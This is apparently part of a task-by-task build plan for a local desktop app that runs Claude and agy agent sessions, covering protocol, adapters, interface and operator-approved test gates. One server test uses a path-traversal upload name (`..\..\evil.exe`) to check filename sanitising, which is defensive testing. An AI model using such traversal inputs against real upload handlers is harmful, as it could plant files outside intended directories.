- Client to service, each with an `id`: `{op: "list"}`, `{op: "harnesses"}` (names, capabilities, cached options), `{op: "probe", harness}`, `{op: "create", folder, harness, options}`, `{op: "resume", session}`, `{op: "subscribe", session, from_seq}`, `{op: "unsubscribe", session}`, `{op: "send", session, incarnation, blocks}`, `{op: "answer", session, incarnation, request_id, input_hash, answer}`, `{op: "interrupt" | "send_queued" | "discard_queued", session, incarnation}`, `{op: "set_option", session, incarnation, name, value}`, `{op: "set_approval", session, incarnation, approval}`, `{op: "add_unsandboxed", command}`, `{op: "seen", session}`, `{op: "usage", since, group_by}`, `{op: "stop", session}`.
- Service to client: `{type: "reply", id, ok: true, result}` or `{type: "reply", id, ok: false, error}` (`Refused` text as-is; anything else logged and sent as "Internal error"); `{type: "event", session, record}`; `{type: "sessions", sessions: [...]}` pushed on every summary change; `{type: "gap", session}` when a subscription must restart from a fresh `from_seq: 1`.
- `POST /upload?token=...&session=...` (multipart, one file): saves under `attachments/<session>/<uuid>-<safe name>`, returns `{path}`. The name is reduced to its basename and stripped of anything but letters, digits, `.`, `-`, `_`.
- `GET /` and static files from `gui_dir`; the page reads the token from its own URL query.
- The `harnesses` reply also carries `load_settings()`'s `hidden_commands`.
- `python -m bridge.server --fake --open [--data-dir DIR]` is a development entry: fake adapter only, prints the URL and opens the default browser.

- [x] **Step 1:** Failing tests with `aiohttp.test_utils` and a `Manager` over `FakeAdapter`: wrong token is 403; `create` then `subscribe` from 1 streams the session's records in order; `send` produces `event` frames ending in a `state` `idle` record; a second client subscribing later gets the same records (two windows); both clients receive a `sessions` frame when a session's state changes; `answer` with a stale `input_hash` returns `ok: false` with the refusal text; an upload named `..\..\evil.exe` is stored inside `attachments/<session>/` with a safe name; an unknown `op` returns `ok: false` and the socket stays open.
- [x] **Step 2:** Run `uv run pytest tests/test_server.py -q`; fail. **Step 3:** Implement. **Step 4:** Pass.
- [x] **Step 5:** Run the whole suite: `uv run pytest -q`. Commit: "Add local service and wire protocol".

### Task 8b: App shell: window, threads and Windows plumbing

Proves the risky desktop parts now, on the fake adapter, instead of at the end.

**Files:**
- Create: `bridge/app.py`, `bridge/jobobject.py`, `bridge/flash.py`, `bridge/gui/index.html` (a placeholder page: connects, lists sessions, has a "send perm to a fake session" button and one external link)
- Test: `tests/test_jobobject.py`, `tests/test_flash.py`

**Interfaces — Produces:**
```python
# app.py
def main(argv: list[str] | None = None) -> int      # flags: --fake, --browser, --data-dir DIR
# jobobject.py
def assign_kill_on_close_job() -> None
# flash.py
def find_window(title: str) -> int                  # hwnd of this process's top-level window with that title, 0 if none
def is_foreground(hwnd: int) -> bool
def flash_window(hwnd: int) -> None                 # FlashWindowEx until the window comes to the foreground; no-op for 0
```
Decisions:
- Threads: pywebview owns the main thread (`webview.start()`); the asyncio service runs in one background thread with its own loop. Anything crossing over uses `loop.call_soon_threadsafe` / `asyncio.run_coroutine_threadsafe`. `flash_window` is called from the service thread and is safe there (plain Win32 calls).
- The window loads `http://127.0.0.1:<port>/?token=<secrets.token_urlsafe(32)>`. `js_api` exposes `pick_folder() -> str | None`, `pick_files() -> list[str]` and `open_external(url)` (`webbrowser.open`, http and https only); the page uses these when `window.pywebview` exists.
- `needs_you_hook` is set to: `hwnd = find_window("Bridge")`; if not `is_foreground(hwnd)`: `flash_window(hwnd)`.
- `assign_kill_on_close_job()` runs first in `main`. Harness children are started with `CREATE_NO_WINDOW`. Account for how `uv run` and Windows job objects interact on Windows 11.
- On window close: `stop_all()`, stop the loop, exit 0.

- [x] **Step 1:** Failing tests: `test_child_dies_with_parent` (a helper Python process calls `assign_kill_on_close_job()`, spawns a sleeping grandchild, prints its pid, and is killed; within 5 s the grandchild is gone); `test_flash_noop_for_zero` (`flash_window(0)` and `is_foreground(0)` do not raise; `is_foreground(0)` is `False`); `test_find_window_finds_a_real_window` (create a hidden-off-screen tkinter window titled `bridge-test-<uuid>`, `find_window` returns non-zero, then destroy it).
- [x] **Step 2:** Run `uv run pytest tests/test_jobobject.py tests/test_flash.py -q`; fail. **Step 3:** Implement the three modules and the placeholder page. **Step 4:** Pass.
- [x] **Step 5: Manual check** with `uv run bridge --fake`: the window opens and lists sessions; pressing the button while another window has focus makes the taskbar button flash; the external link opens in the system browser, not inside the window; the folder dialog returns a path; closing the window leaves no `python` process behind (check Task Manager).
- [x] **Step 6:** Commit: "Add app shell with window, job object and taskbar flash".

---

## Milestone B: the real harnesses

### Task 9: Claude adapter

**Files:**
- Create: `bridge/adapters/claude_map.py`, `bridge/adapters/claude.py`, `tools/claude_probe.py`
- Test: `tests/test_claude_map.py`, `tests/fixtures/claude/*.json`

**Interfaces — Produces:** `ClaudeAdapter()` implementing `Adapter` with `name = "claude"`, `Capabilities(images=True, deny_note=True, app_rules=False)`; and in `claude_map.py`:
```python
def map_message(message: Any, turn_id: str, state: MapState) -> list[Event]     # pure; MapState carries previous cumulative cost and model_usage
def normalise_tool(name: str, tool_input: dict) -> dict                         # Bash/PowerShell -> command; Write/Edit/NotebookEdit -> edit; Read -> read; else other
def options_from_server_info(info: dict, current: dict) -> list[dict]
def commands_from_server_info(info: dict, terminal_only: list[str]) -> list[dict]
```
Facts to build on are in the spec's two spike sections; re-read them. Decisions:
- `ClaudeAgentOptions`: `cli_path=shutil.which("claude")`, `setting_sources=["user","project","local"]`, `system_prompt={"type":"preset","preset":"claude_code"}`, `max_buffer_size=64*1024*1024`, a do-nothing `PreToolUse` hook, `can_use_tool` as the only door for requests, `model`, `effort` and `permission_mode` from `options`, `resume=resume_id`. The child environment is the service's with every `CLAUDE*` variable and `ANTHROPIC_API_KEY` removed.
- `send` starts the SDK `query()` and returns; one long-lived task per session reads `receive_messages()` and emits.
- After a turn whose prompt text starts with `/clear` or `/compact` ends normally, emit `history_cleared` (`how` `clear` or `compact`) before `turn_done`.
- Cost baseline: if a result's cumulative cost is lower than `MapState`'s previous figure (a resumed or reset session), treat the previous figure as zero.
- Options exposed, under the shared names (`mode` is passed to the SDK as `permission_mode`): `model` (midsession, `set_model`), `mode` (midsession, `set_permission_mode`; choices `default`, `acceptEdits`, `auto`, `plan`; default for new sessions `auto`), `effort` (not midsession). `bypassPermissions` and `dontAsk` are never offered.
- `can_use_tool`: `AskUserQuestion` becomes a `question` request (answer returned as `updated_input` with `answers`); `ExitPlanMode` becomes a `plan` request (approve: allow; reject: deny with message `"Denied: <note>"`); anything else is a `permission` request with the normalised tool (deny message `"Denied: <note or 'by the operator'>"`). The callback waits on a future that `answer` resolves; it does not block the adapter's message reader. A cancelled callback (`CancelledError`) emits `request_closed` with `outcome: "lost"`, `by: "auto"` (the one case Task 3's contract allows).
- `ResultMessage`: emit `usage` with tokens and dollars as the difference from `MapState`'s previous cumulative figures, `dollars_source: "reported"`, then `turn_done` (`error_during_execution` after an interrupt is `interrupted`; other errors `failed`).
- `system/status` updates the `mode` option value; after any prompt starting with `/`, re-read `get_server_info()` and `get_context_usage()` and emit `options`, `commands`, `context`. Emit `context` after every turn.
- `Write`/`Edit` results: `tool_updated` with `diff` built from `structuredPatch` and `originalFile`. Image tool results become `output: "[image]"`.
- A message type or system subtype the mapper does not know: one `error` event with the raw payload, and mapping continues (Review Focus 2). Hook and thinking-token system messages are known and ignored.
- `list_sessions` returns `[]` in this version (terminal-session resume is out of scope).

- [x] **Step 1: Gate (Claude tokens, haiku, scratch repo; say "about 6 short turns" and get the operator's yes).** Write `tools/claude_probe.py` that runs a scripted session and dumps every raw message as JSON under `tests/fixtures/claude/`: a plain reply; a `Write` then `Edit`; an `AskUserQuestion`; plan mode with `ExitPlanMode`; an interrupt; `/clear`, `/compact`, `/model haiku`, `/agy-workers:status`; a session opened with `permission_mode="auto"` that runs one shell command, recording whether `can_use_tool` is called under auto mode; and a resume: close the first session, reopen it with `resume=<its id>`, send one short prompt, and record what is replayed and whether the reported cumulative cost continues or restarts. Write what was observed (with versions) into the spec's spike section. Slash commands that fail without a terminal go into `settings.json`'s `hidden_commands` default list.
- [x] **Step 2:** Failing tests in `tests/test_claude_map.py`, each loading a fixture: text chunks map to `text` events; the `Edit` result yields a `diff` with hunks; two consecutive results yield per-turn dollars (second minus first), not the cumulative figure; interrupt yields `turn_done` `interrupted`; `normalise_tool("Bash", {"command": "git status"})` is `{shape: "command", command: "git status", ...}` and `normalise_tool("mcp__x__y", {})` has shape `other`; an invented message `{"type": "weird"}` yields exactly one `error` event (Review Focus 2); a tool result holding a 20 MiB base64 string maps without error and the event's output is `"[image]"` (Review Focus 5); `commands_from_server_info` drops the terminal-only names; the resume fixture's first result after resume yields that turn's dollars only (not the session's whole history again); a message with `parent_tool_use_id` set yields events with that `parent_id`; a `file` block becomes an `Attached file: <path>` line in the prompt text.
- [x] **Step 3:** Run `uv run pytest tests/test_claude_map.py -q`; fail. **Step 4:** Implement `claude_map.py`, then `claude.py`. **Step 5:** Pass.
- [x] **Step 6: Gate (live, haiku, about 3 turns).** `uv run python -m bridge.adapters.claude --smoke <scratch repo>`: opens a session through `Manager`, sends "Reply with the single word ok", prints the logged records, and exits 0 only if the log ends `usage`, `turn_done` normal, `state` idle; then stops the session, resumes it through `Manager.resume`, sends one more prompt and checks the same ending with no replayed records added to the log. Commit: "Add Claude adapter".

### Task 10: ACP client and agy adapter

**Files:**
- Create: `bridge/adapters/acp.py`, `bridge/adapters/agy_map.py`, `bridge/adapters/agy.py`, `tools/agy_probe.py`
- Test: `tests/test_acp.py`, `tests/test_agy_map.py`, `tests/test_agy_adapter.py`, `tests/fixtures/agy/*.jsonl`

**Interfaces — Produces:** `AgyAdapter()` with `name = "agy"`, `Capabilities(images=True, deny_note=False, app_rules=True)`; and:
```python
# acp.py
class AcpClient:
    def __init__(self, argv: list[str], cwd: Path,
                 on_notification: Callable[[str, dict], Awaitable[None]],
                 on_request: Callable[[str, dict], Awaitable[dict]],
                 on_malformed: Callable[[str], Awaitable[None]]): ...      # a line that is not JSON, or JSON that is neither a call, a reply nor a notification
    async def start(self) -> None
    async def call(self, method: str, params: dict, timeout: float | None = None,
                   on_reply: Callable[[dict], Awaitable[None]] | None = None) -> dict           # raises AcpError on an error reply or a dead process; on_reply runs in arrival order (below)
    async def notify(self, method: str, params: dict) -> None
    async def close(self) -> None
    on_exit: Callable[[int | None], Awaitable[None]] | None
# agy_map.py
def map_update(update: dict, turn_id: str, state: AgyMapState) -> list[Event]
def normalise_tool(name: str, args: dict) -> tuple[dict, bool]      # (tool, outside_sandbox); run_command -> command (CommandLine, BypassSandbox); write_file/edit_file -> edit (Path); read_file -> read (Path); else other
def options_from_session(result: dict) -> list[dict]                # from session/new's configOptions: model, thought_level (label "Effort"), mode; all midsession
def usage_from_prompt_result(result: dict, model: str) -> dict      # dollars None, dollars_source "unknown"; all counts None when result has no "usage"
```
Decisions (facts in the spec's spike sections):
- One `agy acp` child per session, started with `cwd=folder` and `creationflags=CREATE_NO_WINDOW`. Lines are newline-delimited JSON-RPC; the reader accepts lines up to 64 MiB (asyncio's default 64 KiB stream limit must be raised).
- Concurrency inside `AcpClient`: one reader task puts **every** inbound message (notification, reply, agent request, malformed line) on one queue, and one consumer task handles them strictly in arrival order. A notification awaits `on_notification`. A reply awaits the call's `on_reply` (if given) and only then resolves the call's future, so nothing that arrived before a reply can be handled after it, and nothing that arrived after it can be handled before `on_reply` has finished. An agent request is the one thing not awaited inline: the consumer starts `on_request` in its own task and moves on, so a permission request that waits minutes for the operator never stops the flow.
- The agy adapter does all order-sensitive work in `on_reply`, never after `await call(...)`: `session/prompt`'s `on_reply` emits `usage` and `turn_done`; `session/load`'s `on_reply` switches `replayed` off. So `turn_done` can never overtake an `ask_question` or plan update, and replayed history can never leak out as live events. `initialize` declares `fs.readTextFile: false`, `fs.writeTextFile: false`, `terminal: false`.
- `open`: `initialize`, then `session/new` (or `session/load` with `resume_id`), then `session/set_config_option` for each of the shared option names given in `options`: `model` -> `model`, `effort` -> `thought_level`, `mode` -> `mode`. `set_option` uses the same mapping, and `options` events always use the shared names.
- After a turn whose prompt text starts with `/compact` (or `/clear`, if agy lists one) ends normally, emit `history_cleared` (`how` `compact` or `clear`) before `turn_done`. Events arriving during `session/load` are emitted with `replayed=True`.
- `send`: starts a task that makes the `session/prompt` call and, when it returns, emits the turn's end; `send` itself returns once the request line has been written. The call:
  `session/prompt` with text blocks as `{type: "text"}` and image blocks as `{type: "image", mimeType, data}`. The result's `usage` becomes a `usage` event, then `turn_done` (`end_turn` normal, `cancelled` interrupted, anything else failed with an `error`).
- `interrupt`: the `session/cancel` notification.
- `session/request_permission`: emit a `permission` request with the normalised tool and `outside_sandbox`; `answer` replies `{"outcome": {"outcome": "selected", "optionId": <the allow_once or reject_once option's id>}}`. If neither kind is offered, deny is `{"outcome": {"outcome": "cancelled"}}`.
- `ask_question` tool call: emit a `question` request with `answer_by: "message"` (options mapped to `{label}`, `is_multi_select` to `multi`). A `write_file` whose args carry `ArtifactMetadata.RequestFeedback == True`: emit a `plan` request with `answer_by: "message"` and the file's `Content` as the plan. For these two, `answer` is not called by the session; the page sends the choice as a normal message ("Approved." / the chosen label / typed text).
- Other updates: `agent_message_chunk` -> `text`, `agent_thought_chunk` -> `thinking`, `tool_call` -> `tool_started`, `tool_call_update` -> `tool_updated` (a `diff` content item becomes `diff` with `old_text`/`new_text`), `usage_update` -> `context`, `available_commands_update` -> `commands`, `config_option_update` -> `options`, `session_info_update` -> `title`. Any other `sessionUpdate`, method or malformed line: one `error` event with the raw payload (Review Focus 2).
- Child exit while a session is live: `error`, `turn_done` failed, later calls raise `AdapterError`.
- `list_sessions` returns `[]` in this version.

- [x] **Step 1:** Build `tests/fixtures/agy/` from the spike capture `docs/spikes/agy-acp/wire.jsonl` (see `docs/spikes/README.md`): one fixture file per case the tests below need, cut from the real lines. No agy call in this step.
- [x] **Step 2:** Failing tests. `tests/test_acp.py` drives `AcpClient` against a small stub child (`python -c` script speaking JSON-RPC on stdio): a call gets its reply; an agent request reaches `on_request` and its return value is sent back; a notification reaches `on_notification`; an error reply raises `AcpError`; killing the stub fails pending calls and fires `on_exit`; a non-JSON line reaches `on_malformed` and the client keeps working; a 1 MiB notification line arrives whole; while one `on_request` is still waiting, a later notification and a later reply are both delivered (no deadlock); twenty notifications arrive in the order sent; a stub that writes notification A, the reply to a pending call, then notification B has them handled as A, `on_reply`, B, even when `on_notification` for A sleeps 50 ms. `tests/test_agy_adapter.py` (stub ACP child, no agy): an `ask_question` update followed at once by the prompt reply leaves the session `waiting`, not `idle`; updates sent during `session/load` are all `replayed=True` and the first update after its reply is not. `tests/test_agy_map.py`: `run_command` with `BypassSandbox: true` normalises to `(command, True)`; the edit update yields a `diff`; `ask_question` yields a `question` request with `answer_by == "message"`; the plan artifact yields a `plan` request; a prompt result without `usage` gives all-`None` counts and source `unknown`; `options_from_session` names the thinking-level option `effort`; opening with `options={"effort": "low"}` sends `set_config_option` with `configId: "thought_level"` (in `test_agy_adapter.py`); a `/compact` turn emits `history_cleared` before `turn_done`; a `file` block becomes an `Attached file: <path>` line; an unknown `sessionUpdate` yields exactly one `error`.
- [x] **Step 3:** Run `uv run pytest tests/test_acp.py tests/test_agy_map.py tests/test_agy_adapter.py -q`; fail. **Step 4:** Implement. **Step 5:** Pass.
- [x] **Step 6: Gate (agy tokens; needs the operator's yes with the estimate below).** `tools/agy_probe.py <scratch repo>` through `Manager` with approval `auto`: (a) "create notes.txt containing hello, then run `git tag probe1`" and check the log shows the edit as a tool call with **no** request at all (the spikes showed agy does not ask for in-workspace edits under the operator's settings; record it if it does) and the `git tag` outside-sandbox request auto-allowed by the unsandboxed list; (b) "run `git push`" (no remote) and check a permission request is opened and waits, then deny it and record what the model does; (c) `/compact`; (d) stop the session, resume it through `Manager.resume` (`session/load`), send "Reply with the single word ok", and check that replayed updates were dropped from the log, that the model, effort and mode chosen before are still in force (re-apply them after load if not), and that usage is counted once. State the estimate as "4 turns on hydrogen-low, about 80k tokens". Write the observations into the spec's spike section; add any slash command that fails to `hidden_commands`. Commit: "Add ACP client and agy adapter".

---

## Milestone C: the interface

All of this milestone is developed against the fake adapter: `uv run bridge --fake` (from Task 8b), or `uv run python -m bridge.server --fake --open` to use the default browser. Task 11 replaces Task 8b's placeholder page. Front-end modules get no automated tests in this version; each task ends with a written manual check run against the fake prompts from Task 3, and a screenshot shown to the operator at the milestone's end. Follow the approved mockups from Task 1 exactly; the mockup's CSS moves into `bridge/gui/`.

### Task 11: Page shell, themes, session list, panes

**Files:** Create `bridge/gui/index.html`, `style.css`, `themes.css`, `js/app.js`, `js/ws.js`, `js/store.js`, `js/sessions.js`, `js/panes.js`

**Interfaces — Produces (used by Tasks 12-14):**
```js
// ws.js
export function connect(onEvent, onSessions, onGap)   // returns {call(op, params) -> Promise<result>} ; reconnects and re-subscribes from each session's last seen seq
// store.js
export const store   // {sessions: Map<id, summary>, logs: Map<id, {records: [], lastSeq}>, panes: [{session}], theme}
export function subscribe(fn)        // fn() after any change
export function applyRecord(session, record)   // folds a record into logs; text/thinking chunks with one message_id merge
// panes.js
export function mountPane(el, sessionId)   // header + chat + composer slots; Tasks 12 and 13 fill them
```
- [x] **Step 1:** Session list grouped "Needs you", "Working", "Done", "Stopped", each row showing folder name, harness, model, state; a New session dialog (folder field with a Browse button that calls pywebview's folder dialog when present, harness, and the options from `harnesses` with a Refresh button calling `probe`).
- [x] **Step 2:** One to four panes in a row/grid, split by dragging a divider, each pane choosing its session from the list (click = show in focused pane; drag onto a pane = show there). Pane layout and theme persist in `localStorage`.
- [x] **Step 3:** Theme `<select>` with the six themes; `data-theme` on `<html>`.
- [x] **Step 3b:** Resume: a `stopped` or `failed` row has a Resume button, and a pane showing such a session has a bar "This session is stopped. Resume" above the composer (composer disabled until resumed). Both call the `resume` op, then re-subscribe from the pane's last seen seq with the new incarnation from the next `state` record. A Stop item in the row's menu calls `stop`.
- [x] **Step 4: Manual check:** create two fake sessions, split into two panes, reload the page: both panes come back with their sessions and theme. Send `crash` to one: its row moves to Stopped/failed, Resume brings it back and a new message works.
- [x] **Step 5:** Commit: "Add page shell, themes, session list and panes".

### Task 12: Chat rendering, cards, composer

**Files:** Create `bridge/gui/js/chat.js`, `cards.js`, `composer.js`, `markdown.js`, `diff.js`

- [x] **Step 1:** `markdown.js`: a small renderer for headings, emphasis, inline and fenced code, lists, links, tables. It builds DOM nodes with `textContent`; it never assigns harness text to `innerHTML`. Links open in the system browser.
- [x] **Step 2:** `chat.js`: render records in order: user messages, streaming text, collapsible thinking, tool rows (title, status, expandable output), diffs via `diff.js` (hunks when present, else old/new text), errors, "auto-allowed: <rule>" notes, a divider for each `history_cleared` record, tool activity with a `parent_id` indented under that tool's row, and the queued message as a pending bubble with Send now and Discard.
- [x] **Step 3:** `cards.js`: permission card (command or path, an "outside sandbox" mark, Allow, Deny, a note field only when the harness's `deny_note` is true, and for agy outside-sandbox requests "Allow and add to my list" which calls `add_unsandboxed` then answers); question card (options as buttons, multi-select, free text); plan card (rendered plan, Approve, Reject with note). Cards with `answer_by: "message"` send the choice as a normal message. A refused answer redraws the card from the log.
- [x] **Step 4:** `composer.js`: multiline input (Enter sends, Shift+Enter newline); `/` at the start opens a filterable menu from the session's `commands` minus `hidden_commands`; pasted images become image blocks with a thumbnail; the attach button uses pywebview's file dialog when present (real path) and otherwise uploads; dropped or pasted non-image files upload and are referenced by the returned path; an Interrupt button replaces Send while the session is working.
- [x] **Step 5: Manual check** against the fake prompts `perm`, `sandbox`, `question`, `plan`, `edit`, `long`, `crash`, `unknown`: each renders, each card answers, `long` interrupts, a message typed during `long` shows as queued and is not sent after the interrupt.
- [x] **Step 6:** Commit: "Add chat rendering, request cards and composer".

### Task 13: Attention, pane header, usage page

**Files:** Create `bridge/gui/js/header.js`, `usage.js`; modify `sessions.js`, `panes.js`

- [x] **Step 1:** "Needs you" pulses on the list row and the pane border; "done, unseen" shows the quieter highlight until the pane is focused (`seen` op). Keyboard: `Ctrl+J` focuses the next session that needs you (showing it in the focused pane if it is in none); `Ctrl+1..4` focuses a pane.
- [x] **Step 2:** The taskbar flash already works from Task 8b; confirm it still fires with the real page.
- [x] **Step 3:** `header.js`: harness, folder, model, effort, mode as dropdowns from the `options` event (disabled when `midsession` is false, with a tooltip saying why), the approval setting (`auto` / `ask everything`, read from the session's summary, shown only when its `app_rules` is true, changed with `set_approval`), and a context meter from `context`.
- [x] **Step 4:** `usage.js`: a view with range buttons (today, 7 days, 30 days) and three tables (by harness, by model, by folder) from the `usage` op; unknown-cost turns are shown as a count beside the dollar total, never folded into it.
- [x] **Step 5: Manual check:** with the window unfocused, send `perm` to a fake session: the taskbar flashes and the row pulses; `Ctrl+J` lands on it; changing the model in the header appears in the next `options` event.
- [x] **Step 6:** Show the operator screenshots of the whole interface on the fake adapter and apply their notes. Commit: "Add attention signals, pane header and usage page".

---

## Milestone D: the app

### Task 14: Finish the app: real adapters, logs, shortcut, README

**Files:** Modify `bridge/app.py`, `README.md`; create `tools/make_shortcut.py`

- [x] **Step 1:** `app.py`: without `--fake`, register `ClaudeAdapter` and `AgyAdapter`; call `recover_after_restart()` at start; when there is no console, send stderr to `%LOCALAPPDATA%\Bridge\logs\bridge_<started>.log`. If `claude` or `agy` is not on the path, the app still starts and that harness is shown as unavailable in the New session dialog with the reason.
- [x] **Step 2:** `tools/make_shortcut.py` writes `Bridge.lnk` at the repo root targeting `uv run --project <repo> bridge` with no console window.
- [x] **Step 3:** README: install steps for a teammate (uv, own `claude` and `agy` logins, clone, `uv sync`, make the shortcut), where data lives, the approval rules and their limits (the spec's Risks, in plain words), and that agy dollar figures are list-price estimates.
- [x] **Step 4: Manual check:** start from `Bridge.lnk`; with `agy` renamed off the path in a test shell, the dialog shows agy as unavailable; closing the window leaves no `python`, `claude` or `agy` process behind.
- [x] **Step 5:** Commit: "Wire real adapters, logging and shortcut".

### Task 15: End-to-end check with the operator (gate)

- [x] **Step 1:** Run `uv run pytest -q`; all pass.
- [x] **Step 2: Gate (the operator drives; Claude on their normal model, agy about 4 turns, state the estimate first).** In a scratch repo, with the operator at the keyboard: a Claude session in auto mode and an agy session side by side; a slash command in each; an image paste in each; an agy `git commit` (auto-allowed, shown as such) and an agy `git push` (asks); an agy question and an agy `/plan`; interrupt one; close the app mid-turn, reopen, resume both; check the usage page against what the two harnesses reported.
- [x] **Step 3:** Fix what fails, each fix with a test in the owning task's test file. Update the spec where reality differed.
- [x] **Step 4:** Commit: "Finish first version". Ask the operator before any push or remote setup.

## Not in this plan

Resuming terminal-started sessions, agent blueprints, the worker and round-table view, cross-harness subagents, team rollout, charts, phone access. See the spec's "Later".
